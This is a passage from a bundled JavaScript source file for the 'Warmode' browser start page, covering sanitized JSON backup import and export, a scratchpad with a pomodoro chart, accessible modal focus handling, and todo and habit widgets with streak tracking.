/** Keys stored as raw plain strings (not necessarily JSON-encoded). */
const RAW_STRING_KEYS = new Set([
  'warmode_zen',
  'warmode_dark',
  'warmode_theme_id',
  'warmode_light_theme_id',
  'warmode_font',
  'warmode_habit_date',
  'warmode_favicon_mode',
  'warmode_link_mode',
  'warmode_hero_greet',
  'warmode_hero_sub',
  'warmode_prompt_user',
  'warmode_prompt_path',
  'warmode_prompt_hash',
  'warmode_streak',
  'warmode_audio_mode',
  'warmode_theme',
]);

/** Raw keys whose semantic value is a string (even if the text looks like "2026" or "true"). */
const RAW_TEXT_KEYS = new Set([
  'warmode_zen',
  'warmode_dark',
  'warmode_theme_id',
  'warmode_light_theme_id',
  'warmode_font',
  'warmode_habit_date',
  'warmode_favicon_mode',
  'warmode_link_mode',
  'warmode_hero_greet',
  'warmode_hero_sub',
  'warmode_prompt_user',
  'warmode_prompt_path',
  'warmode_prompt_hash',
]);

function collectPomoCounterKeys() {
  const keys = [];
  for (let i = 0; i < localStorage.length; i++) {
    const k = localStorage.key(i);
    if (k && k.startsWith('warmode_pomo_') && k !== STORAGE_KEYS.POMO_STATE) {
      keys.push(k);
    }
  }
  return keys;
}

function exportAllData() {
  const payload = buildBackupPayload();
  const blob = new Blob([JSON.stringify(payload, null, 2)], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `warmode-backup-${dayKey(new Date())}.json`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  setTimeout(() => URL.revokeObjectURL(url), 1000);
  showToast('Backup JSON Downloaded');
}

/** Build the backup payload object (separated for testing). */
function buildBackupPayload() {
  const data = {};

  Object.values(STORAGE_KEYS).forEach((k) => {
    const v = localStorage.getItem(k);
    if (v !== null) data[k] = v;
  });

  EXTRA_KEYS.forEach((k) => {
    const v = localStorage.getItem(k);
    if (v !== null) data[k] = v;
  });

  collectPomoCounterKeys().forEach((k) => {
    const v = localStorage.getItem(k);
    if (v !== null) data[k] = v;
  });

  return {
    app: 'Warmode',
    version: BACKUP_VERSION,
    exportedAt: new Date().toISOString(),
    data,
  };
}

function normalizeBackupKey(k) {
  if (typeof k !== 'string') return null;
  if (k.startsWith('warmode_')) return k;
  if (k.startsWith('traichu_')) return 'warmode_' + k.slice('traichu_'.length);
  return null;
}

function isSafeUrl(raw) {
  return normalizeUrl(String(raw ?? '')) !== '#';
}

function sanitizeBookmarks(bookmarks) {
  if (!Array.isArray(bookmarks)) return [];
  return bookmarks.map((section) => {
    if (!section || typeof section !== 'object') return { title: '// SECTION', links: [] };
    const links = Array.isArray(section.links)
      ? section.links.filter((l) => l && typeof l === 'object')
      : [];
    return {
      title: typeof section.title === 'string' ? section.title : '// SECTION',
      links: links.map((l) => ({
        name: typeof l.name === 'string' ? l.name : 'Link',
        url: isSafeUrl(l.url) ? normalizeUrl(l.url) : '#',
      })),
    };
  });
}

function sanitizeDock(dock) {
  if (!Array.isArray(dock)) return [];
  return dock
    .filter((d) => d && typeof d === 'object')
    .map((d) => ({
      name: typeof d.name === 'string' ? d.name : 'App',
      url: isSafeUrl(d.url) ? normalizeUrl(d.url) : '#',
      color: typeof d.color === 'string' && (/^#[0-9a-fA-F]{3,8}$/.test(d.color) || d.color.startsWith('var(--'))
        ? d.color
        : 'var(--color-primary)',
    }));
}

function sanitizeGmails(gmails) {
  if (!Array.isArray(gmails)) return [];
  return gmails
    .filter((g) => g && typeof g === 'object')
    .map((g) => ({
      name: typeof g.name === 'string' ? g.name : '',
      email: typeof g.email === 'string' ? g.email : '',
      color: typeof g.color === 'string' && /^#[0-9a-fA-F]{3,8}$/.test(g.color) ? g.color : '#00897b',
      url: g.url && typeof g.url === 'string' && g.url.trim()
        ? (isSafeUrl(g.url) ? normalizeUrl(g.url) : '')
        : '',
    }));
}

function sanitizeTodos(todos) {
  if (!Array.isArray(todos)) return [];
  return todos
    .filter((t) => t && typeof t === 'object' && typeof t.text === 'string')
    .map((t) => ({
      ...(typeof t.id === 'string' && t.id ? { id: t.id } : {}),
      text: t.text,
      ...(['h', 'm', 'l'].includes(t.prio) ? { prio: t.prio } : {}),
      done: Boolean(t.done),
    }));
}

function sanitizeHabits(habits) {
  if (!Array.isArray(habits)) return [];
  return habits
    .filter((h) => h && typeof h === 'object' && typeof h.text === 'string')
    .map((h) => ({
      ...(typeof h.id === 'string' && h.id ? { id: h.id } : {}),
      text: h.text,
      done: Boolean(h.done),
    }));
}

function sanitizeSnippets(snippets) {
  if (!Array.isArray(snippets)) return [];
  return snippets
    .filter((s) => s && typeof s === 'object' && typeof s.code === 'string')
    .map((s) => ({
      ...(typeof s.id === 'string' && s.id ? { id: s.id } : {}),
      title: typeof s.title === 'string' && s.title ? s.title : 'Snippet',
      code: s.code,
    }));
}

function sanitizeQuickTools(tools) {
  if (!Array.isArray(tools)) return [];
  return tools
    .filter((t) => t && typeof t === 'object' && typeof t.label === 'string' && typeof t.cmd === 'string')
    .map((t) => ({
      label: t.label,
      mode: t.mode === 'fill' ? 'fill' : 'run',
      cmd: t.cmd,
    }));
}

function sanitizeStringMap(obj) {
  if (!obj || typeof obj !== 'object' || Array.isArray(obj)) return {};
  const out = {};
  Object.entries(obj).forEach(([k, v]) => {
    if (typeof k === 'string' && v !== null && v !== undefined) {
      out[k] = String(v);
    }
  });
  return out;
}

function validateSection(key, value) {
  switch (key) {
    case STORAGE_KEYS.TODOS:
    case STORAGE_KEYS.HABITS:
    case STORAGE_KEYS.SNIPPETS:
    case STORAGE_KEYS.DOCK:
    case STORAGE_KEYS.GMAILS:
    case STORAGE_KEYS.QUICK_TOOLS:
    case STORAGE_KEYS.BOOKMARKS:
      return Array.isArray(value);
    case STORAGE_KEYS.CHEATS:
    case STORAGE_KEYS.HABIT_LOG:
    case STORAGE_KEYS.VARS:
      return Boolean(value && typeof value === 'object' && !Array.isArray(value));
    case STORAGE_KEYS.THEME:
    case STORAGE_KEYS.AUDIO_MODE:
    case STORAGE_KEYS.STREAK:
      return typeof value === 'number' && Number.isFinite(value);
    case STORAGE_KEYS.POMO_STATE:
      return Boolean(value && typeof value === 'object' && !Array.isArray(value) && typeof value.status === 'string');
    case STORAGE_KEYS.FOCUS_LEDGER:
      return Boolean(value && typeof value === 'object' && !Array.isArray(value) && Array.isArray(value.sessions));
    case STORAGE_KEYS.FOCUS:
    case STORAGE_KEYS.SCRATCHPAD:
    case STORAGE_KEYS.HERO_GREET:
    case STORAGE_KEYS.HERO_SUB:
    case STORAGE_KEYS.PROMPT_USER:
    case STORAGE_KEYS.PROMPT_PATH:
    case STORAGE_KEYS.PROMPT_HASH:
    case STORAGE_KEYS.HABIT_DATE:
    case STORAGE_KEYS.TASKBAR_VIS:
    case STORAGE_KEYS.FAVICON_MODE:
    case STORAGE_KEYS.LINK_OPEN_MODE:
      return typeof value === 'string';
    default:
      return true;
  }
}

/**
 * Import a backup from raw JSON text (separated for testing).
 * Returns { ok, warnings, reason }. Never executes imported content.
 */
function importBackup(text) {
  let root;
  try {
    root = JSON.parse(text);
  } catch {
    return { ok: false, reason: 'Not valid JSON' };
  }

  if (!root || typeof root !== 'object' || Array.isArray(root)) {
    return { ok: false, reason: 'Top level must be an object' };
  }

  let rawEntries;

  if ('app' in root || 'version' in root || 'data' in root) {
    if (root.app !== 'Warmode') {
      return { ok: false, reason: 'Not a Warmode export' };
    }
    const version = Number(root.version);
    if (!Number.isFinite(version) || version < 1) {
      return { ok: false, reason: 'Unsupported backup version' };
    }
    if (!root.data || typeof root.data !== 'object' || Array.isArray(root.data)) {
      return { ok: false, reason: 'Missing data section' };
    }
    rawEntries = root.data;
  } else {
    // Backward-compatible support for legacy flat backups ({ warmode_*: ... } or { traichu_*: ... }).
    const keys = Object.keys(root);
    const hasWarmodeKeys = keys.some((k) => k.startsWith('warmode_') || k.startsWith('traichu_'));
    if (!hasWarmodeKeys) {
      return { ok: false, reason: 'Not a Warmode export' };
    }
    rawEntries = root;
  }

  const toStore = {};
  const warnings = [];

  Object.entries(rawEntries).forEach(([origKey, rawVal]) => {
    const key = normalizeBackupKey(origKey);
    if (!key) return;
    if (typeof rawVal !== 'string' || rawVal === 'null') {
      warnings.push(key);
      return;
    }

    // Dynamic daily pomo counter keys (warmode_pomo_YYYY-MM-DD).
    if (key.startsWith('warmode_pomo_') && key !== STORAGE_KEYS.POMO_STATE) {
      const n = Number(rawVal);
      if (Number.isFinite(n) && n >= 0) {
        toStore[key] = String(Math.floor(n));
      } else {
        warnings.push(key);
      }
      return;
    }

    // Try JSON.parse; if it fails, allow plain strings for known raw-string keys.
    let parsed;
    let isJson = true;
    try {
      parsed = JSON.parse(rawVal);
    } catch {
      isJson = false;
      parsed = rawVal;
    }

    if (!isJson) {
      if (RAW_STRING_KEYS.has(key)) {
        toStore[key] = rawVal;
      } else {
        warnings.push(key);
      }
      return;
    }

    if (RAW_TEXT_KEYS.has(key)) {
      if (typeof parsed === 'string') {
        toStore[key] = parsed;
      } else if (typeof parsed === 'number' || typeof parsed === 'boolean') {
        toStore[key] = rawVal;
      } else {
        warnings.push(key);
      }
      return;
    }

    if (key === STORAGE_KEYS.BOOKMARKS) {
      if (!Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeBookmarks(parsed));
      return;
    }
    if (key === STORAGE_KEYS.DOCK) {
      if (!Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeDock(parsed));
      return;
    }
    if (key === STORAGE_KEYS.GMAILS) {
      if (!Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeGmails(parsed));
      return;
    }
    if (key === STORAGE_KEYS.TODOS) {
      if (!Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeTodos(parsed));
      return;
    }
    if (key === STORAGE_KEYS.HABITS) {
      if (!Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeHabits(parsed));
      return;
    }
    if (key === STORAGE_KEYS.SNIPPETS) {
      if (!Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeSnippets(parsed));
      return;
    }
    if (key === STORAGE_KEYS.QUICK_TOOLS) {
      if (!Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeQuickTools(parsed));
      return;
    }
    if (key === STORAGE_KEYS.CHEATS || key === STORAGE_KEYS.VARS) {
      if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed)) { warnings.push(key); return; }
      toStore[key] = JSON.stringify(sanitizeStringMap(parsed));
      return;
    }

    if (!validateSection(key, parsed)) {
      warnings.push(key);
      return;
    }

    toStore[key] = RAW_STRING_KEYS.has(key) && typeof parsed === 'string'
      ? parsed
      : JSON.stringify(parsed);
  });

  try {
    Object.entries(toStore).forEach(([k, v]) => localStorage.setItem(k, v));
  } catch (e) {
    return { ok: false, reason: 'Storage quota exceeded while restoring backup' };
  }

  store.loadAll();
  Object.keys(store.data).forEach((k) => store.notify(k, store.data[k]));

  return { ok: true, warnings };
}

function triggerImportData() {
  const input = document.getElementById('import-file');
  if (input) input.click();
}

function importAllData(e) {
  const input = e && e.target ? e.target : null;
  const file = input && input.files ? input.files[0] : null;
  if (!file) return;

  const reader = new FileReader();
  reader.onload = (ev) => {
    input.value = '';
    const result = importBackup(ev.target.result);
    if (result.ok) {
      const msg = result.warnings.length
        ? 'Backup Restored! (some sections skipped) Reloading...'
        : 'Backup Restored! Reloading...';
      showToast(msg);
      setTimeout(() => window.location.reload(), 900);
    } else {
      showToast('Import failed: ' + result.reason);
    }
  };
  reader.onerror = () => {
    input.value = '';
    showToast('Could not read backup file');
  };
  reader.readAsText(file);
}

    exports["exportAllData"] = exportAllData;
    exports["buildBackupPayload"] = buildBackupPayload;
    exports["importBackup"] = importBackup;
    exports["triggerImportData"] = triggerImportData;
    exports["importAllData"] = importAllData;
  });

  __def("scratchpad", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var readWithLegacy = storage.readWithLegacy;
    var core = __req("core");
    var showToast = core.showToast;
    var dayKey = core.dayKey;
    var debounce = core.debounce;
    var backup = __req("backup");
    var exportAllData = backup.exportAllData;
    var triggerImportData = backup.triggerImportData;
    var importAllData = backup.importAllData;

/**
 * Scratchpad Module - Brain dump, telemetry, and JSON backup/restore
 */





const SCRATCHPAD_KEY = 'warmode_scratchpad';

function initScratchpad() {
  const sp = document.getElementById('scratchpad');
  if (!sp) return;

  sp.value = store.get('SCRATCHPAD') || '';
  updateScratchpadStats();

  const saveScratchpad = debounce((value) => {
    const ok = store.set('SCRATCHPAD', value);
    if (!ok) {
      showToast('Storage full — scratchpad changes were not saved');
    }
  }, 300);

  sp.addEventListener('input', (e) => {
    saveScratchpad(e.target.value);
    updateScratchpadStats();
  });

  const fileInput = document.getElementById('import-file');
  if (fileInput) {
    fileInput.value = '';
  }
}

function updateScratchpadStats() {
  const sp = document.getElementById('scratchpad');
  const st = document.getElementById('sp-stats');
  if (!sp || !st) return;
  const val = sp.value.trim();
  const words = val ? val.split(/\s+/).length : 0;
  st.textContent = `${words}w · ${sp.value.length}c`;
}

function toggleScratchpad() {
  const wrap = document.getElementById('scratchpad-wrap');
  if (!wrap) return;
  const willShow = !wrap.classList.contains('show');
  wrap.classList.toggle('show', willShow);

  const btn = document.querySelector('#hint button[onclick*="toggleScratchpad"]');
  if (btn) btn.setAttribute('aria-pressed', String(willShow));

  if (willShow) {
    updateScratchpadStats();
    renderPomoChart();
    const sp = document.getElementById('scratchpad');
    if (sp) sp.focus();
  } else {
    const q = document.getElementById('q');
    if (q) q.focus();
  }
}

function downloadScratchpad() {
  const sp = document.getElementById('scratchpad');
  if (!sp || !sp.value.trim()) {
    showToast('Scratchpad is empty');
    return;
  }
  const blob = new Blob([sp.value], { type: 'text/markdown;charset=utf-8' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `brain-dump-${dayKey(new Date())}.md`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  setTimeout(() => URL.revokeObjectURL(url), 1000);
  showToast('Downloaded .md file');
}

function renderPomoChart() {
  const chart = document.getElementById('pomo-chart');
  if (!chart) return;
  chart.innerHTML = '';
  const ledger = store.get('FOCUS_LEDGER') || {};
  const dailyMap = (ledger.totals && ledger.totals.daily) || {};
  const days = [];
  let maxVal = 4;
  for (let i = 6; i >= 0; i--) {
    const d = new Date(Date.now() - i * 864e5);
    const dk = dayKey(d);
    const count = +readWithLegacy('warmode_pomo_' + dk) || 0;
    const mins = Math.round(Number(dailyMap[dk]?.minutes) || 0);
    if (count > maxVal) maxVal = count;
    const lbl = d.toLocaleDateString('en-US', { weekday: 'narrow' });
    days.push({ lbl, count, mins });
  }
  const frag = document.createDocumentFragment();
  days.forEach(d => {
    const pct = Math.round((d.count / maxVal) * 100);
    const col = document.createElement('div');
    col.className = 'pomo-day';
    col.title = d.mins > 0 ? `${d.count} sessions · ${d.mins}m focus` : `${d.count} sessions`;
    col.innerHTML = `
      <div class="pomo-bar-wrap"><div class="pomo-bar" style="height:${pct}%"></div></div>
      <span class="pomo-lbl">${d.lbl}</span>
    `;
    frag.appendChild(col);
  });
  chart.appendChild(frag);

  const summaryEl = document.getElementById('sp-focus-summary');
  if (summaryEl) {
    const today = dayKey(new Date());
    const daily = dailyMap[today] || { minutes: 0 };
    const overall = (ledger.totals && ledger.totals.overall) || { sessions: 0, minutes: 0 };
    summaryEl.textContent = `${Math.round(Number(daily.minutes) || 0)}m today · ${Math.round(Number(overall.minutes) || 0)}m total (${Number(overall.sessions) || 0}🍅)`;
  }
}

// Backup / restore (implemented in backup.js to keep localStorage concerns isolated)
    exports["initScratchpad"] = initScratchpad;
    exports["toggleScratchpad"] = toggleScratchpad;
    exports["downloadScratchpad"] = downloadScratchpad;
    exports["renderPomoChart"] = renderPomoChart;
    exports["exportAllData"] = exportAllData;
    exports["triggerImportData"] = triggerImportData;
    exports["importAllData"] = importAllData;
  });

  __def("modal", function (module, exports, __req) {
    "use strict";

/**
 * Modal Module - Accessible focus management for the app's modal dialogs.
 *
 * Responsibilities:
 *   - remember which element had focus when a modal opened (the trigger), so
 *     focus can be returned to it on close;
 *   - trap Tab/Shift+Tab within the open modal so keyboard focus never escapes
 *     to the background;
 *   - optionally move focus into the modal for dialogs that don't focus their
 *     own first field.
 *
 * The show/hide toggle (.show class) is owned by each module; this module only
 * wraps focus behaviour, so it can be layered onto the existing open/close
 * functions without changing their DOM logic.
 */

const FOCUSABLE =
  'a[href], button:not([disabled]), input:not([disabled]), ' +
  'textarea:not([disabled]), select:not([disabled]), [tabindex]:not([tabindex="-1"])';

const lastFocused = new Map();

function isVisible(el) {
  return !!(el.offsetWidth || el.offsetHeight || el.getClientRects().length);
}

function focusableEls(modal) {
  return Array.from(modal.querySelectorAll(FOCUSABLE)).filter(isVisible);
}

function trapKeydown(e) {
  if (e.key !== 'Tab') return;
  const modal = e.currentTarget;
  const els = focusableEls(modal);
  if (els.length === 0) {
    e.preventDefault();
    if (typeof modal.focus === 'function') modal.focus({ preventScroll: true });
    return;
  }
  const first = els[0];
  const last = els[els.length - 1];
  if (e.shiftKey) {
    if (document.activeElement === first) {
      e.preventDefault();
      last.focus({ preventScroll: true });
    }
  } else {
    if (document.activeElement === last) {
      e.preventDefault();
      first.focus({ preventScroll: true });
    }
  }
}

/**
 * Prepare a modal for opening: remember the trigger and attach the Tab trap.
 * Call BEFORE moving focus into the modal so the trigger is captured.
 */
function prepareModal(modalId) {
  const modal = document.getElementById(modalId);
  if (!modal) return;
  if (!lastFocused.has(modalId)) {
    lastFocused.set(modalId, document.activeElement);
  }
  modal.removeEventListener('keydown', trapKeydown);
  modal.addEventListener('keydown', trapKeydown);
}

/**
 * Restore focus to the trigger and remove the Tab trap. Call when a modal
 * closes (from any path: close button, Escape, backdrop click).
 */
function restoreModal(modalId) {
  const modal = document.getElementById(modalId);
  if (modal) modal.removeEventListener('keydown', trapKeydown);
  const prev = lastFocused.get(modalId);
  lastFocused.delete(modalId);
  if (prev && typeof prev.focus === 'function' && document.contains(prev)) {
    prev.focus({ preventScroll: true });
  }
}

/** Move focus to the first focusable element inside a modal (for dialogs that
 *  don't focus their own field, e.g. the shortcuts cheat-sheet). */
function focusFirst(modalId) {
  const modal = document.getElementById(modalId);
  if (!modal) return;
  const first = focusableEls(modal)[0];
  if (first) {
    first.focus({ preventScroll: true });
  } else {
    modal.setAttribute('tabindex', '-1');
    modal.focus({ preventScroll: true });
  }
}

    exports["prepareModal"] = prepareModal;
    exports["restoreModal"] = restoreModal;
    exports["focusFirst"] = focusFirst;
  });

  __def("widget", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var readWithLegacy = storage.readWithLegacy;
    var core = __req("core");
    var escapeHTML = core.escapeHTML;
    var showToast = core.showToast;
    var dayKey = core.dayKey;
    var copyText = core.copyText;
    var expandVars = core.expandVars;

/**
 * Widget Module - Tasks, Habits, Snippets
 */




const PRIORITY_WEIGHT = { h: 3, m: 2, l: 1 };

// Pending safe-edit state. An item is never removed from storage when the
// user clicks Edit; it is only updated when the user confirms with Enter.
let editState = null;

function nextId() {
  return (typeof crypto !== 'undefined' && typeof crypto.randomUUID === 'function')
    ? crypto.randomUUID()
    : Date.now().toString(36) + Math.random().toString(36).slice(2, 9);
}

function activeInput() {
  return editState ? document.getElementById(editState.type + '-input') : null;
}

function cancelEdit() {
  if (!editState) return;
  const input = activeInput();
  if (input) {
    input.value = '';
    if (input.classList) input.classList.remove('is-editing');
  }
  editState = null;
}

function initWidget() {
  renderTodos();
  renderHabits();
  renderSnippets();
  checkDailyHabitReset();
  updateStreakBadge();

  store.subscribe('TODOS', renderTodos);
  store.subscribe('HABITS', () => {
    renderHabits();
    updateStreakBadge();
  });
  store.subscribe('SNIPPETS', renderSnippets);
}

function switchWidgetTab(tabName) {
  cancelEdit();
  document.querySelectorAll('.w-tab').forEach(btn => {
    btn.classList.toggle('active', btn.dataset.tab === tabName);
  });
  document.querySelectorAll('.widget-pane').forEach(pane => {
    pane.classList.toggle('active', pane.id === `tab-${tabName}`);
  });
  const clearBtn = document.getElementById('clear-done-btn');
  if (clearBtn) {
    const isTasks = tabName === 'tasks';
    clearBtn.style.visibility = isTasks ? 'visible' : 'hidden';
    clearBtn.style.pointerEvents = isTasks ? 'auto' : 'none';
    clearBtn.tabIndex = isTasks ? 0 : -1;
    clearBtn.setAttribute('aria-hidden', String(!isTasks));
  }
}

function parsePriority(rawText) {
  let prio = null;
  let clean = String(rawText);
  const m = clean.match(/\s*!(h|m|l)\b/i);
  if (m) {
    prio = m[1].toLowerCase();
    clean = clean.replace(m[0], '').trim();
  }
  return { text: clean || String(rawText).trim(), prio };
}

/** Pure non-mutating sort helper for todos (incomplete first, then high->med->low->none). */
function sortTodos(todos) {
  if (!Array.isArray(todos)) return [];
  return todos
    .map((t, i) => ({ t, i }))
    .sort((a, b) => {
      const doneDiff = (a.t.done ? 1 : 0) - (b.t.done ? 1 : 0);
      if (doneDiff !== 0) return doneDiff;
      const prioDiff = (PRIORITY_WEIGHT[b.t.prio] || 0) - (PRIORITY_WEIGHT[a.t.prio] || 0);
      if (prioDiff !== 0) return prioDiff;
      return a.i - b.i;
    });
}

/* ========== TODOS ========== */
function renderTodos() {
  const list = document.getElementById('todo-list');
  if (!list) return;
  const countEl = document.getElementById('todo-count');

  const todos = store.get('TODOS') || [];
  const sorted = sortTodos(todos);

  const doneCount = todos.filter(t => t.done).length;
  if (countEl) countEl.textContent = todos.length ? `(${doneCount}/${todos.length})` : '';

  list.innerHTML = '';
  if (sorted.length === 0) {
    list.innerHTML = '<li class="widget-empty">No tasks yet — add one above (try !h, !m, !l).</li>';
    return;
  }
  const frag = document.createDocumentFragment();

  sorted.forEach(({ t, i }) => {
    const li = document.createElement('li');
    li.className = t.done ? 'todo-done' : '';
    const pill = t.prio
      ? `<span class="prio-pill prio-${escapeHTML(t.prio)}">${escapeHTML(t.prio)}</span>`
      : '';
    li.innerHTML = `
      <label>
        <input type="checkbox" ${t.done ? 'checked' : ''} data-idx="${i}" />
        ${pill}
        <span>${escapeHTML(t.text)}</span>
      </label>
      <div class="row-actions">
        <button type="button" class="del-row-btn" data-idx="${i}" data-act="edit" title="Edit task" aria-label="Edit task ${escapeHTML(t.text)}">✏️</button>
        <button type="button" class="del-row-btn" data-idx="${i}" data-act="del" title="Delete task" aria-label="Delete task ${escapeHTML(t.text)}">×</button>
      </div>
    `;
    frag.appendChild(li);
  });
  list.appendChild(frag);
}

function addTodo(e) {
  if (e.key === 'Escape') {
    if (editState && editState.type === 'todo' && typeof e.stopPropagation === 'function') e.stopPropagation();
    cancelEdit();
    e.preventDefault();
    return;
  }
  if (e.key !== 'Enter') return;
  e.preventDefault();
  const raw = e.target.value.trim();
  if (!raw) { if (editState) cancelEdit(); return; }
  const { text, prio } = parsePriority(raw);

  if (editState && editState.type === 'todo') {
    const todos = store.get('TODOS') || [];
    const idx = editState.id ? todos.findIndex(t => t.id === editState.id) : -1;
    if (idx >= 0) {
      const id = todos[idx].id || editState.id || nextId();
      todos[idx] = { ...todos[idx], id, text, prio, done: todos[idx].done };
    } else {
      todos.push({ id: nextId(), text, prio, done: false });
    }
    store.set('TODOS', todos);
    editState = null;
    e.target.value = '';
    if (e.target.classList) e.target.classList.remove('is-editing');
    return;
  }

  const todos = store.get('TODOS') || [];
  todos.push({ id: nextId(), text, prio, done: false });
  store.set('TODOS', todos);
  e.target.value = '';
}

function editTodo(i) {
  const todos = store.get('TODOS') || [];
  const item = todos[i];
  if (!item) return;
  const input = document.getElementById('todo-input');
  if (!input) return;
  if (!item.id) {
    item.id = nextId();
    store.set('TODOS', todos);
  }
  input.value = item.text + (item.prio ? ` !${item.prio}` : '');
  // Original item stays in storage. Only Enter (save) or Escape (cancel) mutates it.
  editState = { type: 'todo', id: item.id, index: i, original: { text: item.text, prio: item.prio, done: item.done } };
  if (input.classList) input.classList.add('is-editing');
  input.focus();
  if (typeof input.select === 'function') input.select();
}

function toggleTodo(i) {
  const todos = store.get('TODOS') || [];
  if (!todos[i]) return;
  todos[i].done = !todos[i].done;
  store.set('TODOS', todos);
}

function deleteTodo(i) {
  const todos = store.get('TODOS') || [];
  if (!todos[i]) return;
  todos.splice(i, 1);
  store.set('TODOS', todos);
}

function clearDoneTodos() {
  const todos = store.get('TODOS') || [];
  const remaining = todos.filter(t => !t.done);
  if (remaining.length === todos.length) {
    showToast('No completed tasks to clear');
    return;
  }
  store.set('TODOS', remaining);
  showToast('Cleared completed tasks');
}

function prevDayKey(dateKeyStr) {
  const [y, m, d] = dateKeyStr.split('-').map(Number);
  const date = new Date(y, m - 1, d);
  date.setDate(date.getDate() - 1);
  return dayKey(date);
}

function habitLog() {
  return store.get('HABIT_LOG') || {};
}

function saveHabitLog(log) {
  store.set('HABIT_LOG', log);
}

/**
 * Predictable streak calculation.
 * Streak = number of consecutive days ending on `throughDate` where all
 * habits were completed. Returns 0 when throughDate itself is incomplete,
 * so simply opening the app never preserves a streak incorrectly.
 */
function computeStreak(log, throughDate = dayKey(new Date())) {
  if (!log || typeof log !== 'object') return 0;
  let streak = 0;
  let d = throughDate;
  while (log[d] === true) {
    streak += 1;
    d = prevDayKey(d);
  }
  return streak;
}

const nextStreak = computeStreak;

/* ========== HABITS ========== */
function checkDailyHabitReset() {
  const today = dayKey(new Date());
  const lastDate = readWithLegacy('warmode_habit_date');
  const habits = store.get('HABITS') || [];
  const log = habitLog();

  // Mark today incomplete until the user completes all habits.
  if (!(today in log)) {
    log[today] = false;
    saveHabitLog(log);
  }

  if (lastDate && lastDate !== today) {
    if (!(lastDate in log)) {
      log[lastDate] = habits.length > 0 && habits.every(h => h.done);
      saveHabitLog(log);
    }
    habits.forEach(h => { h.done = false; });
    store.set('HABITS', habits);
  }
  try { localStorage.setItem('warmode_habit_date', today); } catch (e) {}
  const streak = computeStreak(log, today);
  try { localStorage.setItem('warmode_streak', String(streak)); } catch (e) {}
  updateStreakBadge();
}

function updateStreakBadge() {
  const badge = document.getElementById('streak-badge');
  const progress = document.getElementById('habit-progress');
  const habits = store.get('HABITS') || [];
  const doneCount = habits.filter(h => h.done).length;
  const allDoneToday = habits.length > 0 && doneCount === habits.length;

  if (progress) {
    progress.textContent = `${doneCount}/${habits.length}`;
    progress.dataset.active = String(allDoneToday);
    progress.hidden = habits.length === 0;
  }
  if (!badge) return;
  const streak = +readWithLegacy('warmode_streak') || 0;

  badge.textContent = `🔥 ${streak}d`;
  badge.dataset.active = String(streak > 0);
  badge.title = streak > 0
    ? `${streak} day${streak === 1 ? '' : 's'} of completing every habit`
    : 'Complete every habit today to start a streak';
  badge.hidden = streak === 0 && !allDoneToday;
}

function renderHabits() {
  const list = document.getElementById('habit-list');
  if (!list) return;

  const habits = store.get('HABITS') || [];
  list.innerHTML = '';
  if (habits.length === 0) {
    list.innerHTML = '<li class="widget-empty">No daily habits yet — add one above.</li>';
    updateStreakBadge();
    return;
  }
  const frag = document.createDocumentFragment();

  habits.forEach((h, i) => {
    const li = document.createElement('li');
    li.className = h.done ? 'todo-done' : '';
    li.innerHTML = `
      <label>
        <input type="checkbox" ${h.done ? 'checked' : ''} data-idx="${i}" />
        <span>${escapeHTML(h.text)}</span>
      </label>
      <div class="row-actions">
        <button type="button" class="del-row-btn" data-idx="${i}" data-act="edit" title="Edit habit" aria-label="Edit habit ${escapeHTML(h.text)}">✏️</button>
        <button type="button" class="del-row-btn" data-idx="${i}" data-act="del" title="Delete habit" aria-label="Delete habit ${escapeHTML(h.text)}">×</button>
      </div>
    `;
    frag.appendChild(li);
  });
  list.appendChild(frag);
  updateStreakBadge();
}

function recomputeHabitStreak(habits) {
  const today = dayKey(new Date());
  const log = habitLog();
  log[today] = habits.length > 0 && habits.every(h => h.done);
  saveHabitLog(log);
  const streak = computeStreak(log, today);
  try { localStorage.setItem('warmode_streak', String(streak)); } catch (e) {}
  updateStreakBadge();
}

function addHabit(e) {
  if (e.key === 'Escape') {
    if (editState && editState.type === 'habit' && typeof e.stopPropagation === 'function') e.stopPropagation();
    cancelEdit();
    e.preventDefault();
    return;
  }
  if (e.key !== 'Enter') return;
  e.preventDefault();
  const val = e.target.value.trim();
  if (!val) { if (editState) cancelEdit(); return; }

  if (editState && editState.type === 'habit') {
    const habits = store.get('HABITS') || [];
    const idx = editState.id ? habits.findIndex(h => h.id === editState.id) : -1;
    if (idx >= 0) {
      const id = habits[idx].id || editState.id || nextId();
      habits[idx] = { ...habits[idx], id, text: val, done: habits[idx].done };
    } else {
      habits.push({ id: nextId(), text: val, done: false });
      recomputeHabitStreak(habits);
    }
    store.set('HABITS', habits);
    editState = null;
    e.target.value = '';
    if (e.target.classList) e.target.classList.remove('is-editing');
    return;
  }

  const habits = store.get('HABITS') || [];
  habits.push({ id: nextId(), text: val, done: false });
  store.set('HABITS', habits);
  recomputeHabitStreak(habits);
  e.target.value = '';
}

function editHabit(i) {
  const habits = store.get('HABITS') || [];
  const item = habits[i];
  if (!item) return;
  const input = document.getElementById('habit-input');
  if (!input) return;
  if (!item.id) {
    item.id = nextId();
    store.set('HABITS', habits);
  }
  input.value = item.text;
  editState = { type: 'habit', id: item.id, index: i, original: { text: item.text, done: item.done } };
  if (input.classList) input.classList.add('is-editing');
  input.focus();
  if (typeof input.select === 'function') input.select();
}

function toggleHabit(i) {
  const habits = store.get('HABITS') || [];
  if (!habits[i]) return;
  habits[i].done = !habits[i].done;
  store.set('HABITS', habits);
  recomputeHabitStreak(habits);
}

function deleteHabit(i) {
  const habits = store.get('HABITS') || [];
  if (!habits[i]) return;
